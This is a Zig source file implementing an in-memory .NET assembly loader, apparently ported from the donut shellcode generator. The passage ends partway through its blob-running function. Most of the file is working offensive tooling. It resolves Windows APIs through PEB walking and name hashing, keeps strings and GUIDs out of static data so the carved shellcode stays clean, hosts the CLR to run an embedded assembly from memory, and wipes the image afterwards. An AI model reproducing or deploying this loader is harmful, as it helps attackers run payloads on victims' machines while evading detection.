//! In-memory .NET assembly loader for Windows (x86 / x86_64).
//!
//! Port of donut's loader/inmem_dotnet.c, including the fixes from
//! donut_ollvm: runtime candidate fallback, default AppDomain, host command
//! line handling, 8100-byte args and UnloadDomain cleanup.
//!
//! Input layout (after apultra decompression, produced by generator.zig):
//!
//!   0   u32  magic "DLN1"            (0x314E4C44)
//!   4   u32  version (1)
//!   8   u32  module type (1=DLL, 2=EXE)
//!   12  u32  assembly length
//!   16  u16  runtime length
//!   18  u16  domain length
//!   20  u16  class length
//!   22  u16  method length
//!   24  u16  args length
//!   26  u16  reserved
//!   28  ...  runtime, domain, class, method, args, assembly (no NULs)
//!
//! Shellcode envelope (same as peloader.zig):
//!
//!   E8 <instlen> | rlen | packlen | key[128] | wipe | packed(blob) | 59 | loader

const std = @import("std");
const builtin = @import("builtin");
const windows = std.os.windows;
const st = @import("struct.zig");
const depack = @import("depack.zig");
const abi = @import("dotnetabi.zig");
const dotnetblob = @import("dotnetblob.zig");

const string = []const u8;

comptime {
    @setEvalBranchQuota(1000000);
}

pub const std_options: std.Options = .{
    .log_level = .err,
};

// ---------------------------------------------------------------------------
// blob format
// ---------------------------------------------------------------------------

pub const blob_magic: u32 = dotnetblob.magic;
pub const blob_version: u32 = dotnetblob.version;
pub const blob_type_net_dll: u32 = dotnetblob.type_dll;
pub const blob_type_net_exe: u32 = dotnetblob.type_exe;
pub const blob_header_len: usize = dotnetblob.header_len;
pub const max_name: usize = dotnetblob.max_name;
pub const max_args: usize = dotnetblob.max_args;

// ---------------------------------------------------------------------------
// COM / Automation ABI
// ---------------------------------------------------------------------------

const HRESULT = abi.HRESULT;
const GUID = abi.GUID;
const BSTR = abi.BSTR;
const Wide = abi.Wide;
const SAFEARRAYBOUND = abi.SAFEARRAYBOUND;
const SAFEARRAY = abi.SAFEARRAY;
const VARIANT = abi.VARIANT;

const VT_NULL: u16 = 1;
const VT_BSTR: u16 = 8;
const VT_VARIANT: u16 = 12;
const VT_UI1: u16 = 17;
const VT_ARRAY: u16 = 0x2000;

const CP_UTF8: u32 = 65001;
const CP_ACP: u32 = 0;
const MEM_COMMIT: u32 = 0x1000;
const MEM_RESERVE: u32 = 0x2000;
const MEM_RELEASE: u32 = 0x8000;
const PAGE_READWRITE: u32 = 0x04;

// vtable slots (see donut loader/clr.h); values are pinned by dotnetabi_test.
const SLOT_QI = abi.slot_qi;
const SLOT_RELEASE = abi.slot_release;
const SLOT_METAHOST_GETRUNTIME = abi.slot_metahost_getruntime;
const SLOT_RUNTIMEINFO_GETINTERFACE = abi.slot_runtimeinfo_getinterface;
const SLOT_RUNTIMEINFO_ISLOADABLE = abi.slot_runtimeinfo_isloadable;
const SLOT_RUNTIMEHOST_START = abi.slot_runtimehost_start;
const SLOT_RUNTIMEHOST_STOP = abi.slot_runtimehost_stop;
const SLOT_RUNTIMEHOST_CREATEDOMAIN = abi.slot_runtimehost_createdomain;
const SLOT_RUNTIMEHOST_GETDEFAULTDOMAIN = abi.slot_runtimehost_getdefaultdomain;
const SLOT_RUNTIMEHOST_UNLOADDOMAIN = abi.slot_runtimehost_unloaddomain;
const SLOT_ASSEMBLY_ENTRYPOINT = abi.slot_assembly_entrypoint;
const SLOT_ASSEMBLY_GETTYPE2 = abi.slot_assembly_gettype2;
const SLOT_METHODINFO_GETPARAMETERS = abi.slot_methodinfo_getparameters;
const SLOT_METHODINFO_INVOKE3 = abi.slot_methodinfo_invoke3;
const SLOT_APPDOMAIN_LOAD3 = abi.slot_appdomain_load3;
const SLOT_TYPE_INVOKEMEMBER3 = abi.slot_type_invokemember3;

// ---------------------------------------------------------------------------
// Win32 dynamic API resolution
// ---------------------------------------------------------------------------

const LDR_DATA_TABLE_ENTRY = extern struct {
    InLoadOrderLinks: windows.LIST_ENTRY,
    InMemoryOrderLinks: windows.LIST_ENTRY,
    Reserved2: [2]?*anyopaque,
    DllBase: ?*anyopaque,
    EntryPoint: ?*anyopaque,
    SizeOfImage: u32,
};

const Api = struct {
    GetProcAddress: ?*const fn (hModule: *anyopaque, lpProcName: [*:0]const u8) callconv(windows.WINAPI) usize = null,
    LoadLibraryA: ?*const fn (lpLibFileName: [*:0]const u8) callconv(windows.WINAPI) ?*anyopaque = null,
    VirtualAlloc: ?*const fn (lpAddress: usize, dwSize: usize, flAllocationType: u32, flProtect: u32) callconv(windows.WINAPI) [*c]u8 = null,
    VirtualFree: ?*const fn (lpAddress: [*c]u8, dwSize: usize, dwFreeType: u32) callconv(windows.WINAPI) u32 = null,
    MultiByteToWideChar: ?*const fn (CodePage: u32, dwFlags: u32, lpMultiByteStr: [*:0]const u8, cbMultiByte: i32, lpWideCharStr: [*]u16, cchWideChar: i32) callconv(windows.WINAPI) i32 = null,
    GetCommandLineW: ?*const fn () callconv(windows.WINAPI) [*:0]u16 = null,
};

inline fn apiOk(api: *const Api) bool {
    inline for (@typeInfo(Api).Struct.fields) |field| {
        if (@field(api, field.name) == null) return false;
    }
    return true;
}

inline fn hashApi(api: string) u32 {
    var h: u32 = 0x6c6c6a62;
    for (api) |item| {
        h = h *% 31 +% (item | 0x20);
    }
    return h;
}

inline fn hashApiZ(p: [*:0]const u8) u32 {
    var h: u32 = 0x6c6c6a62;
    var i: usize = 0;
    while (p[i] != 0) : (i += 1) {
        h = h *% 31 +% (p[i] | 0x20);
    }
    return h;
}

inline fn findApi(api: *Api, base: ?*anyopaque) void {
    const b = base orelse return;
    const dos: *const st.IMAGE_DOS_HEADER = @ptrCast(@alignCast(b));
    if (dos.e_magic != 0x5A4D) return;
    const nt_addr = @intFromPtr(b) + @as(usize, @intCast(dos.e_lfanew));
    const nt: *const st.IMAGE_NT_HEADERS = @ptrFromInt(nt_addr);
    if (nt.Signature != 0x00004550) return;
    if (nt.OptionalHeader.NumberOfRvaAndSizes < 1) return;
    const rva = nt.OptionalHeader.DataDirectory[st.IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (rva == 0) return;
    const exp: *const st.IMAGE_EXPORT_DIRECTORY = @ptrFromInt(@intFromPtr(b) + rva);
    const cnt = exp.NumberOfNames;
    if (cnt == 0) return;
    const funcs: [*]const u32 = @ptrFromInt(@intFromPtr(b) + exp.AddressOfFunctions);
    const names: [*]const u32 = @ptrFromInt(@intFromPtr(b) + exp.AddressOfNames);
    const ords: [*]const u16 = @ptrFromInt(@intFromPtr(b) + exp.AddressOfNameOrdinals);
    var i: usize = 0;
    while (i < cnt) : (i += 1) {
        const name: [*:0]const u8 = @ptrFromInt(@intFromPtr(b) + names[i]);
        const h = hashApiZ(name);
        const addr = @intFromPtr(b) + funcs[ords[i]];
        inline for (@typeInfo(Api).Struct.fields) |field| {
            if (h == comptime hashApi(field.name)) {
                @field(api, field.name) = @ptrFromInt(addr);
            }
        }
    }
}

inline fn getApi(api: *Api) bool {
    const peb = windows.peb();
    const head = &peb.Ldr.InLoadOrderModuleList;
    var cur = head.Flink;
    while (cur != head) : (cur = cur.Flink) {
        const dte: *const LDR_DATA_TABLE_ENTRY = @ptrCast(@alignCast(cur));
        findApi(api, dte.DllBase);
        if (apiOk(api)) return true;
    }
    return false;
}

// ---------------------------------------------------------------------------
// OLE Automation / mscoree / shell32
// ---------------------------------------------------------------------------

const OleApi = struct {
    SafeArrayCreate: ?*const fn (vt: u16, cDims: u32, rgsabound: *const SAFEARRAYBOUND) callconv(windows.WINAPI) ?*SAFEARRAY = null,
    SafeArrayCreateVector: ?*const fn (vt: u16, lLbound: i32, cElements: u32) callconv(windows.WINAPI) ?*SAFEARRAY = null,
    SafeArrayPutElement: ?*const fn (psa: *SAFEARRAY, rgIndices: *i32, pv: ?*const anyopaque) callconv(windows.WINAPI) HRESULT = null,
    SafeArrayDestroy: ?*const fn (psa: *SAFEARRAY) callconv(windows.WINAPI) HRESULT = null,
    SafeArrayGetLBound: ?*const fn (psa: *SAFEARRAY, nDim: u32, plLbound: *i32) callconv(windows.WINAPI) HRESULT = null,
    SafeArrayGetUBound: ?*const fn (psa: *SAFEARRAY, nDim: u32, plUbound: *i32) callconv(windows.WINAPI) HRESULT = null,
    SysAllocString: ?*const fn (psz: [*:0]const u16) callconv(windows.WINAPI) BSTR = null,
    SysFreeString: ?*const fn (bstrString: BSTR) callconv(windows.WINAPI) void = null,
};

const Mscoree = struct {
    CLRCreateInstance: ?*const fn (rclsid: *const GUID, riid: *const GUID, ppInterface: *?*anyopaque) callconv(windows.WINAPI) HRESULT = null,
    CorBindToRuntime: ?*const fn (pwszVersion: ?Wide, pwszBuildFlavor: ?Wide, rclsid: *const GUID, riid: *const GUID, ppv: *?*anyopaque) callconv(windows.WINAPI) HRESULT = null,
};

const ShellApi = struct {
    CommandLineToArgvW: ?*const fn (lpCmdLine: Wide, pNumArgs: *i32) callconv(windows.WINAPI) ?[*]?[*:0]u16 = null,
};

inline fn loadDll(api: *const Api, comptime name: string) ?*anyopaque {
    const n = xz(name);
    return api.LoadLibraryA.?(n);
}

inline fn loadProc(api: *const Api, h: ?*anyopaque, comptime name: string) usize {
    const m = h orelse return 0;
    const n = xz(name);
    return api.GetProcAddress.?(m, n);
}

inline fn loadOle(api: *const Api, ole: *OleApi) bool {
    const h = loadDll(api, "oleaut32.dll") orelse return false;
    inline for (@typeInfo(OleApi).Struct.fields) |field| {
        const p = loadProc(api, h, field.name);
        if (p == 0) return false;
        @field(ole, field.name) = @ptrFromInt(p);
    }
    return true;
}

inline fn loadMscoree(api: *const Api, ms: *Mscoree) bool {
    const h = loadDll(api, "mscoree.dll") orelse return false;
    const p1 = loadProc(api, h, "CLRCreateInstance");
    if (p1 != 0) ms.CLRCreateInstance = @ptrFromInt(p1);
    const p2 = loadProc(api, h, "CorBindToRuntime");
    if (p2 != 0) ms.CorBindToRuntime = @ptrFromInt(p2);
    return ms.CLRCreateInstance != null or ms.CorBindToRuntime != null;
}

inline fn loadShell(api: *const Api, sh: *ShellApi) bool {
    const h = loadDll(api, "shell32.dll") orelse return false;
    const p = loadProc(api, h, "CommandLineToArgvW");
    if (p == 0) return false;
    sh.CommandLineToArgvW = @ptrFromInt(p);
    return true;
}

// ---------------------------------------------------------------------------
// GUIDs (runtime construction keeps them out of .rdata)
// ---------------------------------------------------------------------------

/// Fill a GUID with volatile stores. Returning a GUID by value lets LLVM put
/// 8-byte chunks into .rdata on x86, which breaks the carved shellcode.
inline fn makeGuid(dst: *GUID, comptime d1: u32, comptime d2: u16, comptime d3: u16, comptime d4: [8]u8) void {
    const vp: *volatile GUID = dst;
    vp.Data1 = d1;
    vp.Data2 = d2;
    vp.Data3 = d3;
    inline for (0..8) |i| vp.Data4[i] = d4[i];
}

inline fn clsidMetaHost(dst: *GUID) void {
    makeGuid(dst, 0x9280188d, 0x0e8e, 0x4867, .{ 0xb3, 0x0c, 0x7f, 0xa8, 0x38, 0x84, 0xe8, 0xde });
}
inline fn iidMetaHost(dst: *GUID) void {
    makeGuid(dst, 0xD332DB9E, 0xB9B3, 0x4125, .{ 0x82, 0x07, 0xA1, 0x48, 0x84, 0xF5, 0x32, 0x16 });
}
inline fn iidRuntimeInfo(dst: *GUID) void {
    makeGuid(dst, 0xBD39D1D2, 0xBA2F, 0x486a, .{ 0x89, 0xB0, 0xB4, 0xB0, 0xCB, 0x46, 0x68, 0x91 });
}
inline fn clsidCorRuntimeHost(dst: *GUID) void {
    makeGuid(dst, 0xcb2f6723, 0xab3a, 0x11d2, .{ 0x9c, 0x40, 0x00, 0xc0, 0x4f, 0xa3, 0x0a, 0x3e });
}
inline fn iidCorRuntimeHost(dst: *GUID) void {
    makeGuid(dst, 0xcb2f6722, 0xab3a, 0x11d2, .{ 0x9c, 0x40, 0x00, 0xc0, 0x4f, 0xa3, 0x0a, 0x3e });
}
inline fn iidAppDomain(dst: *GUID) void {
    makeGuid(dst, 0x05F696DC, 0x2B29, 0x3663, .{ 0xAD, 0x8B, 0xC4, 0x38, 0x9C, 0xF2, 0xA7, 0x13 });
}

// ---------------------------------------------------------------------------
// helpers
// ---------------------------------------------------------------------------

/// Same idea as peloader.zig's x(): materialize the string at runtime so it
/// does not end up in .rdata. Volatile stores are used because LLVM can still
/// constant-fold the chunked @memcpy version into a .rdata constant.
inline fn x(comptime str: string) []u8 {
    var buf: [str.len]u8 = undefined;
    const vp: [*]volatile u8 = @ptrCast(&buf);
    comptime var i = 0;
    inline while (i < str.len) : (i += 1) {
        vp[i] = str[i];
    }
    return &buf;
}

inline fn xz(comptime str: string) [*:0]u8 {
    var buf: [str.len + 1]u8 = undefined;
    const src = x(str);
    const vp: [*]volatile u8 = @ptrCast(&buf);
    comptime var i = 0;
    inline while (i < str.len) : (i += 1) {
        vp[i] = src[i];
    }
    vp[str.len] = 0;
    return @ptrCast(&buf);
}

inline fn rd16(p: [*]const u8, o: usize) u16 {
    return @as(u16, p[o]) | (@as(u16, p[o + 1]) << 8);
}

inline fn rd32(p: [*]const u8, o: usize) u32 {
    return @as(u32, p[o]) |
        (@as(u32, p[o + 1]) << 8) |
        (@as(u32, p[o + 2]) << 16) |
        (@as(u32, p[o + 3]) << 24);
}

inline fn succeeded(hr: HRESULT) bool {
    return hr >= 0;
}

inline fn dbg(comptime fmt: []const u8, args: anytype) void {
    if (builtin.output_mode == .Exe) std.debug.print("[dnl] " ++ fmt ++ "\n", args);
}

inline fn vtbl(iface: ?*anyopaque) [*]const ?*const anyopaque {
    const obj: *const *const anyopaque = @ptrCast(@alignCast(iface.?));
    return @as([*]const ?*const anyopaque, @ptrCast(@alignCast(obj.*)));
}

inline fn fnAt(comptime T: type, iface: ?*anyopaque, slot: usize) T {
    // The Exe-only debug logging adds a lot of comptime work; the default
    // 1000-branch quota is not enough when this helper is inlined everywhere.
    comptime {
        @setEvalBranchQuota(1000000);
    }
    return @ptrCast(@alignCast(vtbl(iface)[slot].?));
}

inline fn release(iface: ?*anyopaque) void {
    if (iface) |o| {
        const f = fnAt(*const fn (*anyopaque) callconv(windows.WINAPI) u32, o, SLOT_RELEASE);
        _ = f(o);
    }
}

inline fn emptyVariant() VARIANT {
    var v: VARIANT = undefined;
    v.vt = VT_NULL;
    v.wReserved1 = 0;
    v.wReserved2 = 0;
    v.wReserved3 = 0;
    v.data.brec.pvRecord = null;
    v.data.brec.pRecInfo = null;
    return v;
}

inline fn toWide(api: *const Api, src: []const u8, dst: [*]u16, cap: i32) void {
    if (src.len == 0) {
        dst[0] = 0;
        return;
    }
    var n = api.MultiByteToWideChar.?(CP_UTF8, 0, @ptrCast(src.ptr), @intCast(src.len), dst, cap);
    if (n <= 0) {
        // Windows argv/ANSI input is not necessarily UTF-8.
        n = api.MultiByteToWideChar.?(CP_ACP, 0, @ptrCast(src.ptr), @intCast(src.len), dst, cap);
    }
    if (n > 0) {
        dst[@intCast(n)] = 0;
        return;
    }
    var i: usize = 0;
    const lim: usize = @intCast(cap - 1);
    while (i < src.len and i < lim) : (i += 1) dst[i] = src[i];
    dst[i] = 0;
}

// ---------------------------------------------------------------------------
// CLR interfaces
// ---------------------------------------------------------------------------

const FnQI = *const fn (*anyopaque, *const GUID, *?*anyopaque) callconv(windows.WINAPI) HRESULT;
const FnGetRuntime = *const fn (*anyopaque, Wide, *const GUID, *?*anyopaque) callconv(windows.WINAPI) HRESULT;
const FnIsLoadable = *const fn (*anyopaque, *i32) callconv(windows.WINAPI) HRESULT;
const FnGetInterface = *const fn (*anyopaque, *const GUID, *const GUID, *?*anyopaque) callconv(windows.WINAPI) HRESULT;
const FnStart = *const fn (*anyopaque) callconv(windows.WINAPI) HRESULT;
const FnStop = *const fn (*anyopaque) callconv(windows.WINAPI) HRESULT;
const FnCreateDomain = *const fn (*anyopaque, Wide, ?*anyopaque, *?*anyopaque) callconv(windows.WINAPI) HRESULT;
const FnGetDefaultDomain = *const fn (*anyopaque, *?*anyopaque) callconv(windows.WINAPI) HRESULT;
const FnUnloadDomain = *const fn (*anyopaque, ?*anyopaque) callconv(windows.WINAPI) HRESULT;
const FnLoad3 = *const fn (*anyopaque, *SAFEARRAY, *?*anyopaque) callconv(windows.WINAPI) HRESULT;
const FnEntryPoint = *const fn (*anyopaque, *?*anyopaque) callconv(windows.WINAPI) HRESULT;
const FnGetType2 = *const fn (*anyopaque, BSTR, *?*anyopaque) callconv(windows.WINAPI) HRESULT;
const FnGetParameters = *const fn (*anyopaque, *?*SAFEARRAY) callconv(windows.WINAPI) HRESULT;
const FnInvoke3 = *const fn (*anyopaque, VARIANT, ?*SAFEARRAY, *VARIANT) callconv(windows.WINAPI) HRESULT;
const FnInvokeMember3 = *const fn (*anyopaque, BSTR, i32, ?*anyopaque, VARIANT, ?*SAFEARRAY, *VARIANT) callconv(windows.WINAPI) HRESULT;

const AssemblyCtx = struct {
    icmh: ?*anyopaque = null,
    icri: ?*anyopaque = null,
    icrh: ?*anyopaque = null,
    iu: ?*anyopaque = null,
    ad: ?*anyopaque = null,
    as: ?*anyopaque = null,
    type_: ?*anyopaque = null,
    mi: ?*anyopaque = null,
};

/// Try one runtime version. Returns ICorRuntimeHost on success.
inline fn tryRuntime(icmh: ?*anyopaque, ver: Wide, out_icri: *?*anyopaque) ?*anyopaque {
    out_icri.* = null;
    var iid: GUID = undefined;
    iidRuntimeInfo(&iid);
    var icri: ?*anyopaque = null;
    var hr = fnAt(FnGetRuntime, icmh, SLOT_METAHOST_GETRUNTIME)(icmh.?, ver, &iid, &icri);
    if (!succeeded(hr) or icri == null) return null;

    var loadable: i32 = 0;
    hr = fnAt(FnIsLoadable, icri, SLOT_RUNTIMEINFO_ISLOADABLE)(icri.?, &loadable);
    if (!succeeded(hr) or loadable == 0) {
        release(icri);
        return null;
    }

    var clsid: GUID = undefined;
    clsidCorRuntimeHost(&clsid);
    var iidh: GUID = undefined;
    iidCorRuntimeHost(&iidh);
    var icrh: ?*anyopaque = null;
    hr = fnAt(FnGetInterface, icri, SLOT_RUNTIMEINFO_GETINTERFACE)(icri.?, &clsid, &iidh, &icrh);
    if (!succeeded(hr) or icrh == null) {
        release(icrh);
        release(icri);
        return null;
    }
    out_icri.* = icri;
    return icrh;
}

inline fn runtimeAscii(icmh: ?*anyopaque, comptime ver: string, out_icri: *?*anyopaque) ?*anyopaque {
    var w: [ver.len + 1]u16 = undefined;
    const vp: [*]volatile u16 = @ptrCast(&w);
    comptime var i = 0;
    inline while (i < ver.len) : (i += 1) vp[i] = ver[i];
    vp[ver.len] = 0;
    return tryRuntime(icmh, @ptrCast(&w), out_icri);
}

inline fn loadAssembly(
    api: *const Api,
    ole: *const OleApi,
    ctx: *AssemblyCtx,
    assembly: []u8,
    runtime: Wide,
    domain: Wide,
) bool {
    var ms: Mscoree = .{};
    if (!loadMscoree(api, &ms)) return false;

    if (ms.CLRCreateInstance) |clrCreate| {
        var clsid: GUID = undefined;
        clsidMetaHost(&clsid);
        var iid: GUID = undefined;
        iidMetaHost(&iid);
        const hr = clrCreate(&clsid, &iid, &ctx.icmh);
        dbg("CLRCreateInstance hr={x} icmh={*}", .{ hr, ctx.icmh });
        if (succeeded(hr) and ctx.icmh != null) {
            // v4 -> v2 -> metadata / -r, following donut_ollvm 73777cf.
            // Keep this order in sync with dotnetblob.runtimeCandidates().
            if (runtimeAscii(ctx.icmh, "v4.0.30319", &ctx.icri)) |h| {
                ctx.icrh = h;
                dbg("runtime v4 ok icrh={*}", .{h});
            } else if (runtimeAscii(ctx.icmh, "v2.0.50727", &ctx.icri)) |h| {
                ctx.icrh = h;
                dbg("runtime v2 ok icrh={*}", .{h});
            } else if (runtime[0] != 0) {
                ctx.icrh = tryRuntime(ctx.icmh, runtime, &ctx.icri);
                dbg("runtime blob ok icrh={*}", .{ctx.icrh});
            }

            if (ctx.icrh == null) {
                release(ctx.icmh);
                ctx.icmh = null;
                ctx.icri = null;
            }
        } else {
            release(ctx.icmh);
            ctx.icmh = null;
        }
    }

    // CLRCreateInstance missing or all runtime candidates failed
    if (ctx.icrh == null) {
        if (ms.CorBindToRuntime) |bind| {
            var clsid: GUID = undefined;
            clsidCorRuntimeHost(&clsid);
            var iid: GUID = undefined;
            iidCorRuntimeHost(&iid);
            const hr = bind(null, null, &clsid, &iid, &ctx.icrh);
            dbg("CorBindToRuntime hr={x} icrh={*}", .{ hr, ctx.icrh });
            if (!succeeded(hr) or ctx.icrh == null) return false;
        } else return false;
    }

    const icrh = ctx.icrh.?;
    var hr = fnAt(FnStart, icrh, SLOT_RUNTIMEHOST_START)(icrh);
    dbg("Start hr={x}", .{hr});
    if (!succeeded(hr)) return false;

    if (domain[0] == 0) {
        hr = fnAt(FnGetDefaultDomain, icrh, SLOT_RUNTIMEHOST_GETDEFAULTDOMAIN)(icrh, &ctx.iu);
    } else {
        hr = fnAt(FnCreateDomain, icrh, SLOT_RUNTIMEHOST_CREATEDOMAIN)(icrh, domain, null, &ctx.iu);
    }
    dbg("domain hr={x} iu={*}", .{ hr, ctx.iu });
    if (!succeeded(hr) or ctx.iu == null) return false;

    var iid_ad: GUID = undefined;
    iidAppDomain(&iid_ad);
    hr = fnAt(FnQI, ctx.iu, SLOT_QI)(ctx.iu.?, &iid_ad, &ctx.ad);
    dbg("QI AppDomain hr={x} ad={*}", .{ hr, ctx.ad });
    if (!succeeded(hr) or ctx.ad == null) return false;

    var sab = SAFEARRAYBOUND{
        .cElements = @intCast(assembly.len),
        .lLbound = 0,
    };
    const sa = ole.SafeArrayCreate.?(VT_UI1, 1, &sab) orelse return false;
    const dst: [*]u8 = @ptrCast(@alignCast(sa.pvData orelse {
        _ = ole.SafeArrayDestroy.?(sa);
        return false;
    }));
    var i: usize = 0;
    while (i < assembly.len) : (i += 1) dst[i] = assembly[i];

    hr = fnAt(FnLoad3, ctx.ad, SLOT_APPDOMAIN_LOAD3)(ctx.ad.?, sa, &ctx.as);
    dbg("Load_3 hr={x} as={*}", .{ hr, ctx.as });

    // erase the raw image, just like donut
    i = 0;
    while (i < assembly.len) : (i += 1) dst[i] = 0;
    i = 0;
    while (i < assembly.len) : (i += 1) assembly[i] = 0;

    _ = ole.SafeArrayDestroy.?(sa);
    return succeeded(hr) and ctx.as != null;
}

inline fn invoke3(mi: ?*anyopaque, args_sa: ?*SAFEARRAY) HRESULT {
    const empty = emptyVariant();
    var ret = emptyVariant();
    const hr = fnAt(FnInvoke3, mi, SLOT_METHODINFO_INVOKE3)(mi.?, empty, args_sa, &ret);
    dbg("Invoke_3 hr={x}", .{hr});
    return hr;
}

inline fn invokeEntryPoint(api: *const Api, ole: *const OleApi, sh: *const ShellApi, ctx: *AssemblyCtx, args: Wide) bool {
    var hr = fnAt(FnEntryPoint, ctx.as, SLOT_ASSEMBLY_ENTRYPOINT)(ctx.as.?, &ctx.mi);
    dbg("EntryPoint hr={x} mi={*}", .{ hr, ctx.mi });
    if (!succeeded(hr) or ctx.mi == null) return false;

    var has_params = false;
    var pinfo: ?*SAFEARRAY = null;
    hr = fnAt(FnGetParameters, ctx.mi, SLOT_METHODINFO_GETPARAMETERS)(ctx.mi.?, &pinfo);
    if (succeeded(hr) and pinfo != null) {
        var lo: i32 = 0;
        var hi: i32 = 0;
        const h1 = ole.SafeArrayGetLBound.?(pinfo.?, 1, &lo);
        const h2 = ole.SafeArrayGetUBound.?(pinfo.?, 1, &hi);
        if (succeeded(h1) and succeeded(h2)) has_params = (hi - lo + 1) > 0;
        dbg("GetParameters hr={x} lb={d} ub={d} has={}", .{ hr, lo, hi, has_params });
        _ = ole.SafeArrayDestroy.?(pinfo.?);
    }

    if (!has_params) {
        _ = invoke3(ctx.mi, null);
        return true;
    }

    var argc: i32 = 0;
    var argv: ?[*]?[*:0]u16 = null;
    if (args[0] != 0) {
        argv = sh.CommandLineToArgvW.?(args, &argc);
    } else {
        argv = sh.CommandLineToArgvW.?(api.GetCommandLineW.?(), &argc);
        // donut_ollvm f95fb98: drop the host executable from argv
        if (argv != null and argc > 0) {
            argc -= 1;
            argv = argv.? + 1;
        }
    }
    if (argv == null or argc < 0) argc = 0;

    const str_sa = ole.SafeArrayCreateVector.?(VT_BSTR, 0, @intCast(argc));
    if (str_sa != null and argv != null) {
        var i: i32 = 0;
        while (i < argc) : (i += 1) {
            const bs = ole.SysAllocString.?(argv.?[@intCast(i)].?);
            _ = ole.SafeArrayPutElement.?(str_sa.?, &i, @ptrCast(bs));
        }
    }

    dbg("args argc={d} argv={*} str_sa={*}", .{ argc, argv, str_sa });
    const var_sa = ole.SafeArrayCreateVector.?(VT_VARIANT, 0, 1);
    if (var_sa) |asa| {
        if (str_sa) |ssa| {
            var v = emptyVariant();
            v.vt = VT_ARRAY | VT_BSTR;
            v.data.parray = ssa;
            var idx: i32 = 0;
            const hput = ole.SafeArrayPutElement.?(asa, &idx, @ptrCast(&v));
            dbg("PutElement variant hr={x}", .{hput});
            _ = invoke3(ctx.mi, asa);
            _ = ole.SafeArrayDestroy.?(asa);
            _ = ole.SafeArrayDestroy.?(ssa);
        } else {
            _ = ole.SafeArrayDestroy.?(asa);
            _ = invoke3(ctx.mi, null);
        }
    } else {
        if (str_sa) |ssa| _ = ole.SafeArrayDestroy.?(ssa);
        _ = invoke3(ctx.mi, null);
    }
    return true;
}

inline fn invokeMethod(ole: *const OleApi, sh: *const ShellApi, ctx: *AssemblyCtx, cls: Wide, method: Wide, args: Wide) bool {
    const cls_bstr = ole.SysAllocString.?(cls) orelse return false;
    var hr = fnAt(FnGetType2, ctx.as, SLOT_ASSEMBLY_GETTYPE2)(ctx.as.?, cls_bstr, &ctx.type_);
    dbg("GetType_2 hr={x} type={*}", .{ hr, ctx.type_ });
    _ = ole.SysFreeString.?(cls_bstr);
    if (!succeeded(hr) or ctx.type_ == null) return false;

    const method_bstr = ole.SysAllocString.?(method) orelse return false;

    var args_sa: ?*SAFEARRAY = null;
    if (args[0] != 0) {
        var argc: i32 = 0;
        const argv = sh.CommandLineToArgvW.?(args, &argc);
        if (argv != null and argc > 0) {
            args_sa = ole.SafeArrayCreateVector.?(VT_VARIANT, 0, @intCast(argc));
            if (args_sa) |asa| {
                var i: i32 = 0;
                while (i < argc) : (i += 1) {
                    var v = emptyVariant();
                    v.vt = VT_BSTR;
                    v.data.bstrVal = ole.SysAllocString.?(argv.?[@intCast(i)].?);
                    const h = ole.SafeArrayPutElement.?(asa, &i, @ptrCast(&v));
                    if (!succeeded(h)) {
                        ole.SysFreeString.?(v.data.bstrVal);
                        _ = ole.SafeArrayDestroy.?(asa);
                        args_sa = null;
                        break;
                    }
                }
            }
        }
    }

    // BindingFlags_InvokeMethod | BindingFlags_Static | BindingFlags_Public
    const flags: i32 = 0x100 | 0x8 | 0x10;
    const empty = emptyVariant();
    var ret = emptyVariant();
    hr = fnAt(FnInvokeMember3, ctx.type_, SLOT_TYPE_INVOKEMEMBER3)(
        ctx.type_.?,
        method_bstr,
        flags,
        null,
        empty,
        args_sa,
        &ret,
    );

    dbg("InvokeMember_3 hr={x}", .{hr});
    if (args_sa) |asa| _ = ole.SafeArrayDestroy.?(asa);
    _ = ole.SysFreeString.?(method_bstr);
    return succeeded(hr);
}

inline fn freeAssembly(ctx: *AssemblyCtx) void {
    dbg("free: type={*} mi={*} as={*}", .{ ctx.type_, ctx.mi, ctx.as });
    release(ctx.type_);
    release(ctx.mi);
    release(ctx.as);
    dbg("free: refs released", .{});

    if (ctx.icrh) |h| {
        // donut_ollvm 7194eab: UnloadDomain before Stop; do not skip it for
        // the default domain (it fails harmlessly there).
        if (ctx.ad) |ad| {
            const hu = fnAt(FnUnloadDomain, h, SLOT_RUNTIMEHOST_UNLOADDOMAIN)(h, ad);
            dbg("free: UnloadDomain hr={x}", .{hu});
        }
        const hs = fnAt(FnStop, h, SLOT_RUNTIMEHOST_STOP)(h);
        dbg("free: Stop hr={x}", .{hs});
        release(h);
        ctx.icrh = null;
    }

    release(ctx.ad);
    release(ctx.iu);
    release(ctx.icri);
    release(ctx.icmh);
    ctx.* = .{};
}

inline fn runAssembly(api: *const Api, ole: *const OleApi, sh: *const ShellApi, ctx: *AssemblyCtx, typ: u32, cls: Wide, method: Wide, args: Wide) bool {
    if (typ == blob_type_net_exe) {
        return invokeEntryPoint(api, ole, sh, ctx, args);
    }
    return invokeMethod(ole, sh, ctx, cls, method, args);
}

inline fn runBlob(api: *const Api, blob: []u8) u32 {
    const parsed = dotnetblob.parse(blob) catch return 4;

    const typ = parsed.typ;
    const arg_len = parsed.args.len;
    const runtime = parsed.runtime;
    const domain = parsed.domain;
    const cls = parsed.cls;
    const method = parsed.method;
    const args = parsed.args;
    // The loader erases the raw assembly image after Load_3.
    const assembly = @constCast(parsed.assembly);

    var w_runtime: [max_name + 1]u16 = undefined;
    var w_domain: [max_name + 1]u16 = undefined;
    var w_cls: [max_name + 1]u16 = undefined;
    var w_method: [max_name + 1]u16 = undefined;
    var w_empty: [1]u16 = .{0};

    toWide(api, runtime, &w_runtime, max_name);
    toWide(api, domain, &w_domain, max_name);
    toWide(api, cls, &w_cls, max_name);
    toWide(api, method, &w_method, max_name);

    var args_buf: ?[*]u16 = null;
    var w_args: Wide = @ptrCast(&w_empty);
    if (arg_len != 0) {
        const bytes = (arg_len + 1) * @sizeOf(u16);
        const raw = api.VirtualAlloc.?(0, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (raw == null) return 3;
        args_buf = @ptrCast(@alignCast(raw));
        toWide(api, args, args_buf.?, @intCast(arg_len + 1));
        w_args = @ptrCast(args_buf.?);
    }

    var rc: u32 = 0;
    var ole: OleApi = .{};
    var sh: ShellApi = .{};
    if (!loadOle(api, &ole) or !loadShell(api, &sh)) {
        rc = 5;
    } else {
        var ctx: AssemblyCtx = .{};
        if (!loadAssembly(api, &ole, &ctx, assembly, @ptrCast(&w_runtime), @ptrCast(&w_domain))) {
            freeAssembly(&ctx);
            rc = 6;
